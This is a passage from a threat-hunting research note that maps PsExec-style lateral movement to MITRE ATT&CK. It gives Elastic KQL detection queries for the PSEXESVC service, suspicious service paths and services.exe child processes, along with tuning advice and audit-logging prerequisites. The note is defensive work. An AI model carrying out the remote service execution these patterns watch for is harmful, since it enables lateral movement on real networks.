# Q2: the same service from Security with the installer identity (after enabling Audit Security System Extension)
event.code:"4697"
  and winlog.event_data.ServiceFileName:(*\\Users\\* or *\\Temp\\* or *\\Public\\* or *AppData* or *PSEXESVC*)

# Q3: the PsExec footprint as a process
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.name:(PSEXESVC.exe or PSEXESVC-*.exe)

# Q4: processes launched by services.exe (first-pass review — needs an allowlist)
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.parent.name:"services.exe"
```

### 5.8 MITRE mapping

| ID | Name | Tactic | Relation to the hypothesis | Verification |
|---|---|---|---|---|
| T1569.002 | System Services: Service Execution | Execution | Execution via a temporary service (the PsExec pattern) — MITRE's description names PsExec explicitly | VERIFIED vs attack.mitre.org/techniques/T1569/002 (2026-10-22) |
| T1543.003 | Create or Modify System Process: Windows Service | Persistence / Privilege Escalation | The service installation itself as a persistence mechanism | VERIFIED vs attack.mitre.org/techniques/T1543/003 (2026-10-22) |
| S0029 | PsExec (Tool) | — | The official tool reference; its page documents the techniques used | VERIFIED vs attack.mitre.org/software/S0029 (2026-10-22) |
| T1021.002 | Remote Services: SMB/Windows Admin Shares | Lateral Movement | PsExec writes the binary to ADMIN$ | VERIFIED (listed on the S0029 page) (2026-10-22) |
| T1570 | Lateral Tool Transfer | Lateral Movement | Tool transfer between hosts via shares | VERIFIED (listed on the S0029 page) (2026-10-22) |

> The S0029 page also documents T1136.002 (Create Account: Domain Account) as an additional PsExec capability — add it to the analysis when account creation accompanies the activity.

### 5.9 False positives & noise control

| Noise source | Impact | Control |
|---|---|---|
| Software and driver installation waves | 7045 is very frequent on user machines | Allowlist by path + signature; focus alerts on user-writable paths |
| EDR/RMM agents installing services | Regular false positives on Q1/Q2 | Documented corporate allowlist (goes in the PR) |
| Legitimate IT use of PsExec | Q3 fires for every approved use | Approved host/account list + a usage-logging policy |
| Windows updates | Temporary services | Exclude StartType=OnDemand from Q1 when needed |

**Tuning principle:** the decisive alert combination = (7045 or 4697) + (user-writable path or PSEXESVC) + (LocalSystem/Auto) — the individual pieces are for exploration only.

### 5.10 Lab validation status and rollback

These broader research scenarios were not executed in this contribution. Use the guarded source/policy laboratories in `windows/logging/` and `windows/policies/` for current baseline export, benign marker execution and exact restoration. Additional WMI providers, service scenarios or two-host tests need their own isolated scope and evidence. Never delete a service that existed before the test or substitute a registry import for exact presence/type/value restoration.

---
## 6. Unified MITRE ATT&CK summary (all identifiers verified against the primary source)

| ID | Official name | Tactics | Used in | Verification source | Status |
|---|---|---|---|---|---|
| T1059.001 | Command and Scripting Interpreter: PowerShell | Execution | H-01 | attack.mitre.org/techniques/T1059/001 | VERIFIED 2026-10-22 |
| T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Execution | H-02 | attack.mitre.org/techniques/T1059/003 | VERIFIED 2026-10-22 |
| T1047 | Windows Management Instrumentation | Execution | H-03 | attack.mitre.org/techniques/T1047 | VERIFIED 2026-10-22 |
| T1546.003 | Event Triggered Execution: WMI Event Subscription | Persistence, Privilege Escalation | H-03 | attack.mitre.org/techniques/T1546/003 | VERIFIED 2026-10-22 |
| T1569.002 | System Services: Service Execution | Execution | H-04 | attack.mitre.org/techniques/T1569/002 | VERIFIED 2026-10-22 |
| T1543.003 | Create or Modify System Process: Windows Service | Persistence, Privilege Escalation | H-04 | attack.mitre.org/techniques/T1543/003 | VERIFIED 2026-10-22 |
| T1134.004 | Access Token Manipulation: Parent PID Spoofing | Privilege Escalation, Stealth | H-01, H-02 | attack.mitre.org/techniques/T1134/004 | VERIFIED 2026-10-22 |
| T1021.002 | Remote Services: SMB/Windows Admin Shares | Lateral Movement | H-04 | attack.mitre.org/software/S0029 (Techniques Used) | VERIFIED 2026-10-22 |
| T1570 | Lateral Tool Transfer | Lateral Movement | H-04 | attack.mitre.org/software/S0029 (Techniques Used) | VERIFIED 2026-10-22 |
| S0029 | PsExec (Tool) | — | H-04 | attack.mitre.org/software/S0029 | VERIFIED 2026-10-22 |

> Every verification was performed by reading the primary attack.mitre.org pages on 2026-10-22 (not from secondary sources or memory). Any additional identifier proposed during review must pass the same step before being merged.

---

## 7. Shared data-collection prerequisites across the hypotheses (notice for the shared PR)

| Prerequisite | Purpose | Hypotheses relying on it | Default state |
|---|---|---|---|
| Audit Process Creation (Success) | 4688 | H-01, H-02, H-03 | Off by default — needs auditpol/GPO |
| Include command line in process creation events | Command line in 4688 | H-01, H-02, H-03 | Off by default (GPO) |
| Audit Security System Extension (Success) | 4697 | H-04 | Off by default — needs auditpol/GPO |
| PowerShell Script Block Logging | 4104 | H-01 | Off by default (GPO/Registry) |
| Sysmon 1 + WMI events (19–21) + 3 + 11 | The most precise source for all hypotheses | H-01..H-04 | Requires installing Sysmon with a config |
| WMI-Activity/Operational channel into Elastic | 5857/5858/5861 | H-03 | The channel exists in Windows; collection must be enabled in the integration |

> This table is the "shared contract" owned by CS-01..CS-05 infra work — any change to it goes through the shared PR and is never applied to the primary workstation.

---

## 8. Evidence and scope at integration

The original draft described an earlier preparation environment without authenticated repository access. That historical limitation is not the current project state. PR #3 was published by arwagalal416-droid and its CS-01 dependency is now inspectable in docs/scope.md. No private task bundle or uncommitted validator output is used as acceptance evidence here.

The canonical implementation, actual test commands and hosted runtime results are recorded in docs/verification.md and tests/evidence/. Current source/ingestion/policy results must not be attributed to the unexecuted examples in this research note. In particular, WMI subscriptions, additional Sysmon IDs, the broad KQL searches and remote PsExec examples below have not been executed or accepted as implemented coverage.

Identifiers/names were cross-checked with the linked MITRE primary pages during integration. Source review is not query execution, endpoint delivery, prevention or independent QA sign-off. The project deliberately retains labelled synthetic inputs separately from actual endpoint events.

---

## 9. Primary sources (accessed 2026-10-22)

**MITRE ATT&CK:**
- https://attack.mitre.org/techniques/T1059/001 (PowerShell)
- https://attack.mitre.org/techniques/T1059/003 (Windows Command Shell)
- https://attack.mitre.org/techniques/T1047 (Windows Management Instrumentation)
- https://attack.mitre.org/techniques/T1546/003 (WMI Event Subscription)
- https://attack.mitre.org/techniques/T1569/002 (System Services: Service Execution)
- https://attack.mitre.org/techniques/T1543/003 (Windows Service)
- https://attack.mitre.org/techniques/T1134/004 (Parent PID Spoofing)
- https://attack.mitre.org/software/S0029 (PsExec)
- https://attack.mitre.org/detectionstrategies/DET0202 (Behavioral Detection of Windows Command Shell Execution)
- https://attack.mitre.org/detectionstrategies/DET0489 (Behavior-chain detection for T1134.004)

**Microsoft Learn:**
- Event 4688: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688 (requires Audit Process Creation; command line via the Include command line GPO)
- Event 4697: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4697
- Audit Security System Extension: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-security-system-extension (the main reason for the recommendation: 4697)
- PowerShell Logging (4104 / Script Block Logging — off by default): https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows
- Sysmon: https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon and https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events (Event IDs 19–21: WMI filter/consumer/binding)
- Minimum recommended audit policy: https://learn.microsoft.com/en-us/windows/security/operating-system-security/device-management/use-windows-event-forwarding-to-assist-in-intrusion-detection

**Elastic:**
- ECS Process fields: https://www.elastic.co/docs/reference/ecs/ecs-process
- ECS field reference: https://www.elastic.co/docs/reference/ecs/ecs-field-reference
- Elastic Security ECS field reference: https://www.elastic.co/docs/reference/security/fields-and-object-schemas/siem-field-reference
- Winlogbeat exported fields: https://www.elastic.co/guide/en/beats/winlogbeat/8.19/exported-fields-ecs.html
- Subscriptions (Basic is free; features like suppression are higher-tier): https://www.elastic.co/subscriptions

**Trusted secondary sources (guidance only, never the basis for identifiers):**
- Red Canary Threat Detection Report — Windows Management Instrumentation (role of 5861): https://redcanary.com/threat-detection-report/techniques/windows-management-instrumentation/

---

## 10. Integration review and boundaries

The conflict with the canonical CS-06 contract was resolved by retaining that contract and preserving this contributor research in a separate file. Review corrected stale access/test statements, unsupported cross-source certainty and broad manual rollback instructions. The native implementation does not enable these additional providers or deploy these exploratory exclusions.

No policy, service or offensive scenario was executed by this documentation PR. Revert the integration commit to remove the research addition; Windows policy rollback remains a separate guarded lab operation. Independent operational QA acceptance remains tracked in the project evidence ledger.
